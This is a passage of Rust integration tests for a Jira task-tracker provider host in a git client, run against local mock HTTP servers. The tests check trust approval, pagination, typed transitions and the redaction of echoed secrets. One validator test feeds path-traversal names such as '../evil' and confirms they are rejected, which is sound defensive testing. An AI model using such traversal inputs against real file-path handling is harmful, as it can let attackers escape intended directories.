//! Integration tests for the QuickJS Task Tracker Host (`v2` contract, bundled `providers/jira.js`
//! for Cloud & Data Center, `v1` `ScriptHelper` shim, credential trust binding, cancellation &
//! deadline propagation, typed transition fields, HTTP proxy routing, secret redaction, and
//! matched-task commit prefixing).

use std::collections::BTreeMap;
use std::fs;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use base64::engine::general_purpose::STANDARD as BASE64_STANDARD;
use base64::Engine;
use serde_json::{json, Value};
use tempfile::TempDir;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpListener;
use tokio::sync::Notify;

use crate::adapter::{AdapterRegistry, ProjectContext};
use crate::config::{load_repo_state, save_repo_state, ConfigPaths, ProxyConfig, RepoLocalState};
use crate::error::ErrorCategory;
use crate::git::{GitCommand, GitRunner};
use crate::platform::keyring::{
    InMemorySecretStore, OsKeyringStore, SecretManager, SecretStore, DEFAULT_KEYRING_SERVICE,
};
use crate::project::{
    FsWatcherConfig, MutationContentionPolicy, MutationOperation, ProjectActorConfig,
    ProjectManager, RemotePollConfig,
};
use crate::tracker::host::{ProviderExecutionContext, QuickJsTrackerHost};
use crate::tracker::loader::{
    app_provider_path, repo_provider_path, resolve_provider_script, validate_provider_type,
};
use crate::tracker::service::{
    add_tracker_comment, approve_task_tracker_trust, fetch_tracker_tasks,
    find_matched_task_for_branch, get_tracker_actions, get_tracker_branch_name,
    get_tracker_commit_prefix, get_tracker_task_details, get_tracker_task_url,
    get_tracker_transitions, run_tracker_action, transition_tracker_task,
    try_provider_commit_prefix,
};
use crate::tracker::types::{
    AddTaskCommentRequest, ApproveTaskTrackerTrustRequest, GetTaskActionsRequest,
    GetTaskBranchNameRequest, GetTaskDetailsRequest, GetTaskTransitionsRequest, GetTaskUrlRequest,
    GetTrackerCommitPrefixRequest, ProviderScriptSource, RunTaskActionRequest, TaskItem,
    TaskStatusCategory, TaskTrackerContractVersion, TrackerTrustFingerprint, TransitionFieldType,
    TransitionFieldValue, TransitionTaskRequest,
};
use crate::workflows::{
    commit_only, get_task_tracker_settings_with_app_dir, CommitRequest,
    TaskTrackerSettingsResponse, WorkflowContext,
};

async fn approve_current_trust(
    wf_ctx: &WorkflowContext,
    config_paths: &ConfigPaths,
    secrets: Arc<dyn SecretStore>,
) -> Result<TaskTrackerSettingsResponse, crate::error::AppError> {
    let snapshot =
        get_task_tracker_settings_with_app_dir(wf_ctx, secrets.clone(), Some(config_paths.app_dir()))
            .await?;
    let expected = TrackerTrustFingerprint {
        provider_type: snapshot
            .provider
            .provider_type
            .clone()
            .unwrap_or_default(),
        script_source: snapshot
            .resolved_script_source
            .unwrap_or(ProviderScriptSource::Bundled),
        script_sha256: snapshot.resolved_script_sha256.clone().unwrap_or_default(),
        allowed_origins: snapshot.resolved_allowed_origins.clone(),
    };
    approve_task_tracker_trust(
        wf_ctx,
        config_paths,
        secrets,
        &ApproveTaskTrackerTrustRequest {
            project_id: wf_ctx.handle.project_id().to_string(),
            expected,
        },
    )
    .await
}

// ---------------------------------------------------------------------------
// Minimal Local Mock HTTP Server (zero external test crate dependencies)
// ---------------------------------------------------------------------------

#[derive(Debug, Clone)]
struct RecordedHttpRequest {
    method: String,
    target: String,
    headers: BTreeMap<String, String>,
    body: String,
}

#[derive(Debug, Clone)]
struct MockHttpResponse {
    status: u16,
    reason: &'static str,
    content_type: &'static str,
    body: String,
}

impl MockHttpResponse {
    fn json(status: u16, val: &Value) -> Self {
        Self {
            status,
            reason: status_reason(status),
            content_type: "application/json",
            body: val.to_string(),
        }
    }

    fn no_content() -> Self {
        Self {
            status: 204,
            reason: "No Content",
            content_type: "text/plain",
            body: String::new(),
        }
    }
}

fn status_reason(code: u16) -> &'static str {
    match code {
        200 => "OK",
        201 => "Created",
        204 => "No Content",
        400 => "Bad Request",
        401 => "Unauthorized",
        404 => "Not Found",
        410 => "Gone",
        500 => "Internal Server Error",
        _ => "OK",
    }
}

async fn start_mock_http_server<F>(handler: F) -> (String, Arc<Mutex<Vec<RecordedHttpRequest>>>)
where
    F: Fn(&RecordedHttpRequest) -> MockHttpResponse + Send + Sync + 'static,
{
    let listener = TcpListener::bind("127.0.0.1:0")
        .await
        .expect("mock HTTP server should bind ephemeral loopback port");
    let addr = listener.local_addr().expect("local addr should exist");
    let recorded: Arc<Mutex<Vec<RecordedHttpRequest>>> = Arc::new(Mutex::new(Vec::new()));
    let recorded_clone = Arc::clone(&recorded);
    let handler = Arc::new(handler);

    tokio::spawn(async move {
        loop {
            let Ok((mut stream, _)) = listener.accept().await else {
                break;
            };
            let recorded_conn = Arc::clone(&recorded_clone);
            let handler_conn = Arc::clone(&handler);
            tokio::spawn(async move {
                if let Some(req) = read_single_http_request(&mut stream).await {
                    recorded_conn.lock().unwrap().push(req.clone());
                    let resp = handler_conn(&req);
                    let raw = format!(
                        "HTTP/1.1 {} {}\r\nContent-Type: {}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                        resp.status,
                        resp.reason,
                        resp.content_type,
                        resp.body.len(),
                        resp.body
                    );
                    let _ = stream.write_all(raw.as_bytes()).await;
                    let _ = stream.shutdown().await;
                }
            });
        }
    });

    (format!("http://127.0.0.1:{}", addr.port()), recorded)
}

async fn start_stalling_http_server() -> (String, Arc<Notify>) {
    let listener = TcpListener::bind("127.0.0.1:0")
        .await
        .expect("stalling mock server should bind");
    let addr = listener.local_addr().expect("local addr should exist");
    let request_received = Arc::new(Notify::new());
    let notify_clone = Arc::clone(&request_received);

    tokio::spawn(async move {
        loop {
            let Ok((mut stream, _)) = listener.accept().await else {
                break;
            };
            let notify_conn = Arc::clone(&notify_clone);
            tokio::spawn(async move {
                let mut buf = [0u8; 1024];
                let _ = stream.read(&mut buf).await;
                notify_conn.notify_waiters();
                // Hold TCP socket open without replying so client must honor cancellation/deadline.
                tokio::time::sleep(Duration::from_secs(30)).await;
            });
        }
    });

    (format!("http://127.0.0.1:{}", addr.port()), request_received)
}

async fn read_single_http_request(stream: &mut tokio::net::TcpStream) -> Option<RecordedHttpRequest> {
    let mut buf = Vec::with_capacity(4096);
    let mut chunk = [0u8; 2048];
    let header_end;
    loop {
        let n = stream.read(&mut chunk).await.ok()?;
        if n == 0 {
            return None;
        }
        buf.extend_from_slice(&chunk[..n]);
        if let Some(pos) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
            header_end = pos + 4;
            break;
        }
        if buf.len() > 256 * 1024 {
            return None;
        }
    }

    let header_text = String::from_utf8_lossy(&buf[..header_end - 4]);
    let mut lines = header_text.split("\r\n");
    let req_line = lines.next()?;
    let mut parts = req_line.split_whitespace();
    let method = parts.next()?.to_string();
    let target = parts.next()?.to_string();

    let mut headers = BTreeMap::new();
    let mut content_length: usize = 0;
    for line in lines {
        if let Some((k, v)) = line.split_once(':') {
            let key = k.trim().to_ascii_lowercase();
            let val = v.trim().to_string();
            if key == "content-length" {
                content_length = val.parse::<usize>().unwrap_or(0);
            }
            headers.insert(key, val);
        }
    }

    while buf.len() < header_end + content_length {
        let n = stream.read(&mut chunk).await.ok()?;
        if n == 0 {
            break;
        }
        buf.extend_from_slice(&chunk[..n]);
    }

    let body = String::from_utf8_lossy(&buf[header_end..buf.len().min(header_end + content_length)])
        .into_owned();

    Some(RecordedHttpRequest {
        method,
        target,
        headers,
        body,
    })
}

async fn setup_test_repo(
    project_id: &str,
) -> (TempDir, TempDir, ConfigPaths, ProjectManager, WorkflowContext) {
    let repo_dir = TempDir::new().expect("repo tempdir should be created");
    let app_base = TempDir::new().expect("app tempdir should be created");
    let config_paths = ConfigPaths::from_base_dir(app_base.path());

    let git = GitRunner::resolve_default(None)
        .await
        .expect("git should resolve");
    git.run(
        GitCommand::new("init")
            .cwd(repo_dir.path())
            .stage("test.init"),
    )
    .await
    .expect("git init should succeed");
    git.run(
        GitCommand::new("config")
            .cwd(repo_dir.path())
            .args(["--local", "user.name", "Allex"])
            .stage("test.name"),
    )
    .await
    .expect("git config user.name should succeed");
    git.run(
        GitCommand::new("config")
            .cwd(repo_dir.path())
            .args(["--local", "user.email", "dev@studio.test"])
            .stage("test.email"),
    )
    .await
    .expect("git config user.email should succeed");

    let pm = ProjectManager::new();
    let handle = pm
        .open_project(ProjectActorConfig {
            project_id: project_id.to_string(),
            repo_path: repo_dir.path().to_path_buf(),
            git_dirs: None,
            git_runner: git,
            watcher: FsWatcherConfig {
                enabled: false,
                ..FsWatcherConfig::default()
            },
            poller: RemotePollConfig {
                interval: Duration::ZERO,
                ..RemotePollConfig::default()
            },
        })
        .await
        .expect("open_project should succeed");

    let mut proj_ctx = ProjectContext::new(repo_dir.path());
    proj_ctx.project_id = project_id.to_string();
    proj_ctx.project_name = "TestGame".to_string();
    proj_ctx.adapter_id = "generic".to_string();

    let wf_ctx = WorkflowContext::new(
        handle,
        proj_ctx,
        Arc::new(AdapterRegistry::with_defaults()),
    );

    (repo_dir, app_base, config_paths, pm, wf_ctx)
}

// ---------------------------------------------------------------------------
// 1. Provider Resolution & Security Validation
// ---------------------------------------------------------------------------

#[test]
fn provider_loader_validates_names_and_enforces_repo_over_app_over_bundled_precedence() {
    assert!(validate_provider_type("").is_err());
    assert!(validate_provider_type("../evil").is_err());
    assert!(validate_provider_type("a/b").is_err());
    assert!(validate_provider_type("a\\b").is_err());
    assert_eq!(validate_provider_type("Jira").unwrap(), "jira");

    let repo_dir = TempDir::new().unwrap();
    let app_dir = TempDir::new().unwrap();

    // 1. Falls back to bundled jira.js when neither repo nor app has a file
    let bundled = resolve_provider_script("jira", repo_dir.path(), app_dir.path())
        .expect("bundled jira.js should resolve");
    assert_eq!(bundled.source, ProviderScriptSource::Bundled);
    assert!(bundled.script.contains("fetchTasks"));

    // 2. App-level override in <AppDir>/providers/jira.js wins over bundled
    let app_script_path = app_provider_path(app_dir.path(), "jira");
    fs::create_dir_all(app_script_path.parent().unwrap()).unwrap();
    fs::write(
        &app_script_path,
        "module.exports = { fetchTasks: () => [] }; // app",
    )
    .unwrap();

    let from_app = resolve_provider_script("jira", repo_dir.path(), app_dir.path())
        .expect("app-level jira.js should resolve");
    assert_eq!(from_app.source, ProviderScriptSource::AppDir);
    assert!(from_app.script.contains("// app"));

    // 3. Repo-local override in <Repo>/.gitquay/providers/jira.js wins over app-level
    let repo_script_path = repo_provider_path(repo_dir.path(), "jira");
    fs::create_dir_all(repo_script_path.parent().unwrap()).unwrap();
    fs::write(
        &repo_script_path,
        "module.exports = { fetchTasks: () => [] }; // repo",
    )
    .unwrap();

    let from_repo = resolve_provider_script("jira", repo_dir.path(), app_dir.path())
        .expect("repo-local jira.js should resolve");
    assert_eq!(from_repo.source, ProviderScriptSource::RepoLocal);
    assert!(from_repo.script.contains("// repo"));

    // 4. Unknown provider returns structured error with OpenSettings recovery
    let missing = resolve_provider_script("nonexistent", repo_dir.path(), app_dir.path())
        .expect_err("unknown provider must fail");
    assert_eq!(missing.category, ErrorCategory::InvalidInput);
}

// ---------------------------------------------------------------------------
// 2. Bundled providers/jira.js (Data Center + Typed Transitions + Redaction)
// ---------------------------------------------------------------------------

#[tokio::test]
async fn bundled_jira_uses_legacy_dgs_rest_api_and_keyring_token() {
    let auth = format!("Basic {}", BASE64_STANDARD.encode("dev@studio.test:legacy-token"));
    let (base_url, recorded) = start_mock_http_server(move |req| {
        if req.method == "GET"
            && req.target.starts_with("/rest/api/3/search/jql")
            && req.headers.get("authorization") == Some(&auth)
        {
            return MockHttpResponse::json(200, &json!({ "isLast": true, "issues": [] }));
        }
        MockHttpResponse::json(401, &json!({ "errorMessages": ["Authentication required"] }))
    })
    .await;
    let (repo, _app_base, paths, _pm, ctx) = setup_test_repo("legacy-jira").await;
    fs::write(
        repo.path().join("dgs.json"),
        json!({
            "TaskTracker": {
                "Type": "jira",
                "Config": { "RestAPI": base_url, "DeploymentType": "cloud", "Board": 7 },
                "UserSettings": [{ "Name": "APIToken" }]
            }
        })
        .to_string(),
    )
    .unwrap();
    let secrets = Arc::new(InMemorySecretStore::new());
    let account = SecretManager::<OsKeyringStore>::tracker_secret_account("legacy-jira", "APIToken");
    secrets
        .set_secret(DEFAULT_KEYRING_SERVICE, &account, "legacy-token")
        .unwrap();

    let approval = approve_current_trust(&ctx, &paths, secrets.clone()).await.unwrap();
    assert!(approval.trust_approved);
    let fetched = fetch_tracker_tasks(&ctx, &paths, secrets).await.unwrap();
    assert!(fetched.configured);
    assert!(fetched.tasks.is_empty());
    assert_eq!(recorded.lock().unwrap().len(), 1);
}

#[tokio::test]
async fn bundled_jira_datacenter_full_v2_lifecycle_typed_transitions_and_validation_redaction() {
    let secret_token = "jira-super-secret-token";
    let secret_token_b64 = BASE64_STANDARD.encode(secret_token);
    let expected_auth = format!(
        "Basic {}",
        BASE64_STANDARD.encode(format!("allex@studio.test:{secret_token}"))
    );
    let expected_auth_srv = expected_auth.clone();
    let secret_for_echo = secret_token.to_string();
    let secret_b64_for_echo = secret_token_b64.clone();

    let (base_url, recorded) = start_mock_http_server(move |req| {
        if req.headers.get("authorization").map(String::as_str) != Some(expected_auth_srv.as_str())
        {
            return MockHttpResponse::json(
                401,
                &json!({ "errorMessages": ["Authentication required"] }),
            );
        }

        if req.method == "GET" && req.target.starts_with("/rest/api/2/search") {
            if req.target.contains("startAt=0") {
                return MockHttpResponse::json(
                    200,
                    &json!({
                        "startAt": 0,
                        "maxResults": 2,
                        "total": 3,
                        "issues": [
                            {
                                "key": "PROJ-42",
                                "fields": {
                                    "summary": "Tune vehicle suspension",
                                    "issuetype": { "name": "Story" },
                                    "priority": { "name": "High" },
                                    "status": {
                                        "name": "In Progress",
                                        "statusCategory": { "key": "indeterminate" }
                                    }
                                }
                            },
                            {
                                "key": "PROJ-43",
                                "fields": {
                                    "summary": "Fix crash on map unload",
                                    "issuetype": { "name": "Bug" },
                                    "priority": { "name": "Critical" },
                                    "status": {
                                        "name": "Code Review",
                                        "statusCategory": { "key": "indeterminate" }
                                    }
                                }
                            }
                        ]
                    }),
                );
            }
            return MockHttpResponse::json(
                200,
                &json!({
                    "startAt": 2,
                    "maxResults": 2,
                    "total": 3,
                    "issues": [
                        {
                            "key": "PROJ-44",
                            "fields": {
                                "summary": "Verify skybox exposure",
                                "issuetype": { "name": "Task" },
                                "priority": { "name": "Medium" },
                                "status": {
                                    "name": "QA Testing",
                                    "statusCategory": { "key": "indeterminate" }
                                }
                            }
                        }
                    ]
                }),
            );
        }

        if req.method == "GET" && req.target.starts_with("/rest/api/2/issue/PROJ-42/transitions") {
            assert!(
                req.target.contains("expand=transitions.fields"),
                "jira.js must request expand=transitions.fields"
            );
            return MockHttpResponse::json(
                200,
                &json!({
                    "transitions": [
                        {
                            "id": "21",
                            "name": "Submit for Review",
                            "to": {
                                "name": "In Review",
                                "statusCategory": { "key": "indeterminate" }
                            },
                            "fields": {}
                        },
                        {
                            "id": "31",
                            "name": "Resolve Issue",
                            "to": {
                                "name": "Done",
                                "statusCategory": { "key": "done" }
                            },
                            "fields": {
                                "resolution": {
                                    "name": "Resolution",
                                    "required": true,
                                    "schema": { "type": "resolution" },
                                    "allowedValues": [
                                        { "id": "10000", "name": "Done" },
                                        { "id": "10001", "name": "Won't Do" }
                                    ]
                                },
                                "customfield_select": {
                                    "name": "Environment",
                                    "required": true,
                                    "schema": { "type": "option" },
                                    "allowedValues": [
                                        { "id": "200", "value": "Staging" },
                                        { "id": "201", "value": "Production" }
                                    ]
                                },
                                "customfield_multi": {
                                    "name": "Target Platforms",
                                    "required": true,
                                    "schema": { "type": "array", "items": "option" },
                                    "allowedValues": [
                                        { "id": "301", "value": "Win64" },
                                        { "id": "302", "value": "Linux" }
                                    ]
                                },
                                "customfield_points": {
                                    "name": "Story Points",
                                    "required": true,
                                    "schema": { "type": "number" }
                                },
                                "customfield_verified": {
                                    "name": "Requires Hotfix",
                                    "required": true,
                                    "schema": { "type": "boolean" }
                                },
                                "comment": {
                                    "name": "Comment",
                                    "required": false,
                                    "schema": { "type": "string", "custom": "textarea" }
                                }
                            }
                        }
                    ]
                }),
            );
        }

        if req.method == "POST" && req.target == "/rest/api/2/issue/PROJ-42/transitions" {
            let body: Value = serde_json::from_str(&req.body).unwrap_or(Value::Null);
            let tr_id = body
                .pointer("/transition/id")
                .and_then(Value::as_str)
                .unwrap_or("");
            if tr_id == "31" && body.pointer("/fields/resolution").is_none() {
                // Intentionally echo a known secret & Base64 secret in server validation response
                return MockHttpResponse::json(
                    400,
                    &json!({
                        "errorMessages": [format!("Validation failed for token {}", secret_for_echo)],
                        "errors": {
                            "resolution": format!("Resolution is required (echo {})", secret_b64_for_echo)
                        }
                    }),
                );
            }

            // Strictly assert Jira expected JSON payload types for every custom field!
            assert_eq!(body.pointer("/fields/resolution"), Some(&json!({ "id": "10000" })));
            assert_eq!(
                body.pointer("/fields/customfield_select"),
                Some(&json!({ "id": "200" })),
                "custom single-select option must serialize as Jira option object"
            );
            assert_eq!(
                body.pointer("/fields/customfield_multi"),
                Some(&json!([{ "id": "301" }, { "id": "302" }])),
                "custom multi-select must serialize as array of Jira option objects"
            );
            assert_eq!(
                body.pointer("/fields/customfield_points").and_then(Value::as_f64),
                Some(3.5),
                "number field must serialize as JSON number, not string"
            );
            assert_eq!(
                body.pointer("/fields/customfield_verified").and_then(Value::as_bool),
                Some(false),
                "required boolean=false must be preserved as JSON boolean false"
            );
            assert_eq!(
                body.pointer("/update/comment/0/add/body").and_then(Value::as_str),
                Some("Verified on test track")
            );
            return MockHttpResponse::no_content();
        }

        if req.method == "POST" && req.target == "/rest/api/2/issue/PROJ-42/comment" {
            return MockHttpResponse::json(201, &json!({ "id": "9001" }));
        }

        if req.method == "GET" && req.target.starts_with("/rest/api/2/issue/PROJ-42") {
            return MockHttpResponse::json(
                200,
                &json!({
                    "key": "PROJ-42",
                    "fields": {
                        "summary": "Tune vehicle suspension",
                        "description": "Adjust spring stiffness.\n- [x] Profile tire friction\n- [ ] Verify off-road grip",
                        "issuetype": { "name": "Story" },
                        "priority": { "name": "High" },
                        "status": {
                            "name": "In Progress",
                            "statusCategory": { "key": "indeterminate" }
                        },
                        "assignee": { "displayName": "Allex" },
                        "reporter": { "displayName": "Lead Designer" },
                        "labels": ["physics", "vehicles"],
                        "subtasks": [
                            {
                                "key": "PROJ-45",
                                "fields": {
                                    "summary": "Update wheel blueprint",
                                    "status": { "name": "Done", "statusCategory": { "key": "done" } }
                                }
                            }
                        ],
                        "issuelinks": [
                            {
                                "type": { "outward": "blocks" },
                                "outwardIssue": {
                                    "key": "PROJ-50",
                                    "fields": { "summary": "Release milestone build" }
                                }
                            }
                        ],
                        "comment": {
                            "comments": [
                                {
                                    "id": "101",
                                    "author": { "displayName": "QA Engineer" },
                                    "body": "Looks promising on dirt tracks",
                                    "created": "2026-12-08T10:00:00Z"
                                }
                            ]
                        }
                    }
                }),
            );
        }

        MockHttpResponse::json(404, &json!({ "errorMessages": ["Not found"] }))
    })
    .await;

    let (repo_dir, _app_base, config_paths, _pm, wf_ctx) = setup_test_repo("proj-jira").await;
    let secrets = Arc::new(InMemorySecretStore::new());

    fs::write(
        repo_dir.path().join("gitquay.json"),
        json!({
            "version": 1,
            "taskTracker": {
                "type": "jira",
                "config": {
                    "baseUrl": base_url,
                    "projectKey": "PROJ",
                    "maxResults": 2
                },
                "userSettings": [
                    { "key": "email", "label": "Email", "secret": false },
                    { "key": "apiToken", "label": "API Token", "secret": true }
                ]
            }
        })
        .to_string(),
    )
    .unwrap();

    // Non-secret email in state.json, secret apiToken strictly in OS Keyring
    let mut state = RepoLocalState::default();
    state
        .task_tracker_settings
        .insert("email".to_string(), "allex@studio.test".to_string());
    save_repo_state(wf_ctx.handle.git_dir(), &state).unwrap();

    let token_account =
        SecretManager::<OsKeyringStore>::tracker_secret_account("proj-jira", "apiToken");
    secrets
        .set_secret(DEFAULT_KEYRING_SERVICE, &token_account, secret_token)
        .unwrap();

    // User approves provider + destination trust before secrets are released
    let approved_settings = approve_current_trust(&wf_ctx, &config_paths, secrets.clone())
        .await
        .expect("approving tracker trust should succeed");
    assert!(approved_settings.trust_approved);

    // 1. fetchTasks (Data Center offset pagination across 2 pages)
    let fetched = fetch_tracker_tasks(&wf_ctx, &config_paths, secrets.clone())
        .await
        .expect("fetch_tracker_tasks should succeed");
    assert!(fetched.configured);
    assert_eq!(fetched.provider_type.as_deref(), Some("jira"));
    assert_eq!(fetched.script_source, Some(ProviderScriptSource::Bundled));
    assert_eq!(
        fetched.capabilities.contract_version,
        TaskTrackerContractVersion::V2
    );
    assert!(fetched.capabilities.fetch_tasks);
    assert!(fetched.capabilities.get_task_details);
    assert!(fetched.capabilities.get_transitions);
    assert!(fetched.capabilities.transition_task);
    assert!(fetched.capabilities.add_comment);
    assert!(fetched.capabilities.get_branch_name_for_task);
    assert!(fetched.capabilities.get_commit_prefix);
    assert_eq!(fetched.tasks.len(), 3);
    assert_eq!(fetched.tasks[0].key, "PROJ-42");
    assert_eq!(
        fetched.tasks[0].status_category,
        TaskStatusCategory::InProgress
    );
    assert_eq!(
        fetched.tasks[0].branch_hint.as_deref(),
        Some("feature/PROJ-42")
    );
    assert_eq!(fetched.tasks[1].status_category, TaskStatusCategory::Review);
    assert_eq!(
        fetched.tasks[1].branch_hint.as_deref(),
        Some("bugfix/PROJ-43")
    );
    assert_eq!(
        fetched.tasks[2].status_category,
        TaskStatusCategory::Testing
    );

    // 2. getTaskUrlForBranch
    let url_res = get_tracker_task_url(
        &wf_ctx,
        &config_paths,
        secrets.clone(),
        &GetTaskUrlRequest {
            project_id: "proj-jira".to_string(),
            branch_name: "feature/PROJ-42".to_string(),
        },
    )
    .await
    .expect("get_tracker_task_url should succeed");
    assert_eq!(
        url_res.url.as_deref(),
        Some(format!("{base_url}/browse/PROJ-42").as_str())
    );

    // 3. getTaskDetails
    let details_res = get_tracker_task_details(
        &wf_ctx,
        &config_paths,
        secrets.clone(),
        &GetTaskDetailsRequest {
            project_id: "proj-jira".to_string(),
            task_key: "PROJ-42".to_string(),
        },
    )
    .await
    .expect("get_tracker_task_details should succeed");
    assert_eq!(details_res.details.assignee.as_deref(), Some("Allex"));
    assert_eq!(details_res.details.labels, vec!["physics", "vehicles"]);
    assert_eq!(details_res.details.checklist.len(), 3);
    assert_eq!(details_res.details.links.len(), 2);
    assert_eq!(details_res.details.comments.len(), 1);

    // 4. getTransitions (with expand=transitions.fields)
    let tr_res = get_tracker_transitions(
        &wf_ctx,
        &config_paths,
        secrets.clone(),
        &GetTaskTransitionsRequest {
            project_id: "proj-jira".to_string(),
            task_key: "PROJ-42".to_string(),
        },
    )
    .await
    .expect("get_tracker_transitions should succeed");
    assert_eq!(tr_res.transitions.len(), 2);
    let resolve_tr = &tr_res.transitions[1];
    assert_eq!(resolve_tr.id, "31");
    assert_eq!(resolve_tr.fields.len(), 6);
    assert_eq!(
        resolve_tr
            .fields
            .iter()
            .find(|f| f.id == "customfield_multi")
            .unwrap()
            .field_type,
        TransitionFieldType::MultiSelect
    );
    assert_eq!(
        resolve_tr
            .fields
            .iter()
            .find(|f| f.id == "customfield_points")
            .unwrap()
            .field_type,
        TransitionFieldType::Number
    );
    assert_eq!(
        resolve_tr
            .fields
            .iter()
            .find(|f| f.id == "customfield_verified")
            .unwrap()
            .field_type,
        TransitionFieldType::Boolean
    );

    // 5. transitionTask -> HTTP 400 validation MUST redact echoed raw & Base64 secrets!
    let failed_tr = transition_tracker_task(
        &wf_ctx,
        &config_paths,
        secrets.clone(),
        &TransitionTaskRequest {
            project_id: "proj-jira".to_string(),
            task_key: "PROJ-42".to_string(),
            transition_id: "31".to_string(),
            fields: BTreeMap::new(),
        },
    )
    .await
    .expect("400 validation should return structured TransitionTaskResult");
    assert!(!failed_tr.success);
    let msg = failed_tr.message.as_deref().unwrap_or("");
    let res_err = failed_tr
        .field_errors
        .get("resolution")
        .map(String::as_str)
        .unwrap_or("");
    assert!(!msg.contains(secret_token));
    assert!(!msg.contains(&secret_token_b64));
    assert!(msg.contains("[REDACTED]"));
    assert!(!res_err.contains(secret_token));
    assert!(!res_err.contains(&secret_token_b64));
    assert!(res_err.contains("[REDACTED]"));

    // 6. transitionTask -> typed fields serialized to exact Jira schema types (checked by mock server!)
    let ok_tr = transition_tracker_task(
        &wf_ctx,
        &config_paths,
        secrets.clone(),
        &TransitionTaskRequest {
            project_id: "proj-jira".to_string(),
            task_key: "PROJ-42".to_string(),
            transition_id: "31".to_string(),
            fields: BTreeMap::from([
                (
                    "resolution".to_string(),
                    TransitionFieldValue::Text("10000".to_string()),
                ),
                (
                    "customfield_select".to_string(),
                    TransitionFieldValue::Text("200".to_string()),
                ),
                (
                    "customfield_multi".to_string(),
                    TransitionFieldValue::StringList(vec!["301".to_string(), "302".to_string()]),
                ),
                (
                    "customfield_points".to_string(),
                    TransitionFieldValue::Number(3.5),
                ),
                (
                    "customfield_verified".to_string(),
                    TransitionFieldValue::Boolean(false),
                ),
                (
                    "comment".to_string(),
                    TransitionFieldValue::Text("Verified on test track".to_string()),
                ),
            ]),
        },
    )
    .await
    .expect("typed transition with all required Jira fields should succeed");
    assert!(ok_tr.success);

    // 7. addComment, getBranchNameForTask, getCommitPrefix
    let comment_res = add_tracker_comment(
        &wf_ctx,
        &config_paths,
        secrets.clone(),
        &AddTaskCommentRequest {
            project_id: "proj-jira".to_string(),
            task_key: "PROJ-42".to_string(),
            text: "Branch ready for QA".to_string(),
        },
    )
    .await
    .expect("add_tracker_comment should succeed");
    assert_eq!(comment_res.comment_id.as_deref(), Some("9001"));

    let branch_sug = get_tracker_branch_name(
        &wf_ctx,
        &config_paths,
        secrets.clone(),
        &GetTaskBranchNameRequest {
            project_id: "proj-jira".to_string(),
            task: fetched.tasks[1].clone(),
        },
    )
    .await
    .expect("get_tracker_branch_name should succeed");
    assert!(branch_sug.from_provider);
    assert_eq!(branch_sug.branch_name.as_deref(), Some("bugfix/PROJ-43"));

    let prefix_res = get_tracker_commit_prefix(
        &wf_ctx,
        &config_paths,
        secrets.clone(),
        &GetTrackerCommitPrefixRequest {
            project_id: "proj-jira".to_string(),
            branch_name: "feature/PROJ-42".to_string(),
            task: None,
        },
    )
    .await
    .expect("get_tracker_commit_prefix should succeed");
    assert!(prefix_res.from_provider);
    assert_eq!(prefix_res.prefix.as_deref(), Some("PROJ-42 #comment "));

    assert!(recorded.lock().unwrap().len() >= 7);
}

// ---------------------------------------------------------------------------
// 3. Jira Cloud `/rest/api/3/search/jql` with `nextPageToken` Cursor Pagination
// ---------------------------------------------------------------------------

#[tokio::test]
async fn bundled_jira_cloud_uses_search_jql_with_next_page_token_and_auto_detects_atlassian_net() {
    // 1. Direct Cloud mock where legacy `/rest/api/3/search` returns 410 Gone
    let (base_url, recorded) = start_mock_http_server(|req| {
        if req.target.starts_with("/rest/api/3/search?") || req.target == "/rest/api/3/search" {
            return MockHttpResponse::json(
                410,
                &json!({ "errorMessages": ["The requested API has been removed. Migrate to /rest/api/3/search/jql"] }),
            );
        }
        if req.method == "GET" && req.target.starts_with("/rest/api/3/search/jql") {
            assert!(
                !req.target.contains("startAt="),
                "Jira Cloud /search/jql must use nextPageToken, not startAt"
            );
            if !req.target.contains("nextPageToken=") {
                return MockHttpResponse::json(
                    200,
                    &json!({
                        "isLast": false,
                        "nextPageToken": "tok-page-2",
                        "issues": [
                            {
                                "key": "CLD-1",
                                "fields": {
                                    "summary": "Cloud issue one",
                                    "issuetype": { "name": "Story" },
                                    "status": { "name": "In Progress", "statusCategory": { "key": "indeterminate" } }
                                }
                            }
                        ]
                    }),
                );
            }
            assert!(req.target.contains("nextPageToken=tok-page-2"));
            return MockHttpResponse::json(
                200,
                &json!({
                    "isLast": true,
                    "issues": [
                        {
                            "key": "CLD-2",
                            "fields": {
                                "summary": "Cloud issue two",
                                "issuetype": { "name": "Bug" },
                                "status": { "name": "To Do", "statusCategory": { "key": "new" } }
                            }
                        }
                    ]
                }),
            );
        }
        MockHttpResponse::json(404, &json!({ "errorMessages": ["Not found"] }))
    })
    .await;

    let (repo_dir, _app_base, config_paths, _pm, wf_ctx) = setup_test_repo("proj-cloud").await;
    let secrets = Arc::new(InMemorySecretStore::new());

    fs::write(
        repo_dir.path().join("gitquay.json"),
        json!({
            "version": 1,
            "taskTracker": {
                "type": "jira",
                "config": {
                    "baseUrl": base_url,
                    "deploymentType": "cloud",
                    "apiVersion": "3",
                    "maxResults": 1
                },
                "userSettings": []
            }
        })
        .to_string(),
    )
    .unwrap();

    let fetched = fetch_tracker_tasks(&wf_ctx, &config_paths, secrets.clone())
        .await
        .expect("Jira Cloud /search/jql pagination should succeed");
    assert_eq!(fetched.tasks.len(), 2);
    assert_eq!(fetched.tasks[0].key, "CLD-1");
    assert_eq!(fetched.tasks[1].key, "CLD-2");
    assert_eq!(recorded.lock().unwrap().len(), 2);

    // 2. Documented `https://*.atlassian.net` config without explicit deploymentType/apiVersion
    //    auto-selects `/rest/api/3/search/jql` (verified via mock HTTP proxy on loopback).
    let (proxy_url, proxy_reqs) = start_mock_http_server(|req| {
        assert!(
            req.target
                .starts_with("http://studio.atlassian.net/rest/api/3/search/jql"),
            "atlassian.net host must automatically call /rest/api/3/search/jql, got: {}",
            req.target
        );
        MockHttpResponse::json(
            200,
            &json!({
                "isLast": true,
                "issues": [
                    {
                        "key": "ATL-9",
                        "fields": {
                            "summary": "Auto-detected Atlassian Cloud",
                            "status": { "name": "In Progress", "statusCategory": { "key": "indeterminate" } }
                        }
                    }
                ]
            }),
        )
    })
    .await;

    fs::write(
        repo_dir.path().join("gitquay.json"),
        json!({
            "version": 1,
            "taskTracker": {
                "type": "jira",
                "config": {
                    "baseUrl": "http://studio.atlassian.net"
                },
                "userSettings": []
            }
        })
        .to_string(),
    )
    .unwrap();

